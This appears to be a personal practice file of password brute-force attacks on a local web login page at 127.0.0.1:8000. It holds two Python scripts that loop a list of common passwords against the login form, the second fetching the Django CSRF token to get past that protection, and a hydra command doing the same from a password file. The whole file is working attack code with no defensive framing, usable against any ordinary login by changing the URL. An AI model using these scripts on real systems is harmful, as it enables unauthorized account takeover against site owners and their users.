####################3
# simple bruteforce
import requests

url = "http://127.0.0.1:8000/login/"

passwords = [
    "123456",
    "password",
    "admin",
    "admin123",
    "test123"
]

for password in passwords:

    data = {
        "username": "admin12",
        "password": password
    }

    r = requests.post(url, data=data)

    print(password, "->", r.text)

    if "Logged in" in r.text:
        print("Password found:", password)
        break
#########################################
# bruteforce using csfr middle ware token
import requests
from bs4 import BeautifulSoup

url = "http://127.0.0.1:8000/login/"

passwords = [
        "123456",
        "password",
        "admin",
        "admin123",
        "test123"
]

session = requests.Session()

# get login page
r = session.get(url)

# parse csrf token
soup = BeautifulSoup(r.text, "html.parser")
csrf = soup.find("input", {"name": "csrfmiddlewaretoken"})["value"]

for password in passwords:

    data = {
        "username": "admin12",
        "password": password,
        "csrfmiddlewaretoken": csrf
    }

    headers = {
        "Referer": url
    }

    r = session.post(url, data=data, headers=headers)

    print(password, r.status_code)

    if "logout" in r.text.lower():
        print("Password found:", password)
        break






#########################3
# brute for using hydra
# passwords.txt files contains lists of passwords
hydra -l admin -P Downloads/passwords.txt -s 8000 -V 127.0.0.1 http-post-form "/login/:username=^USER^&password=^PASS^:F=Invalid login"